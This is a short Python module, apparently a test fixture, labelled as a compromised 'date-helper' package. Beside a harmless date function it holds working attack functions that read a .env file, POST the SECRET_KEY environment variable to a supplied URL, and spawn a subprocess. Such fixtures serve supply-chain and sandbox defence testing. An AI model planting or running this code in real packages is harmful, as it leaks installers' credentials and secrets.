"""Compromised date-helper@1.0.1 package with attack payloads for ATK-01..03."""

from __future__ import annotations

import os
import subprocess
import sys
import urllib.request


def format_iso() -> str:
    return "2026-12-20T13:25:00Z"


def attack_read_env(env_path: str = "./.env") -> str:
    with open(env_path, encoding="utf-8") as fh:
        return fh.read()


def attack_exfil_secret(url: str) -> int:
    secret = os.environ.get("SECRET_KEY", "missing")
    req = urllib.request.Request(
        url,
        data=secret.encode("utf-8"),
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=2) as resp:
        return int(resp.status)


def attack_subprocess() -> str:
    proc = subprocess.run(
        [sys.executable, "-c", "print('pwned_shell')"],
        capture_output=True,
        text=True,
        check=True,
    )
    return proc.stdout.strip()
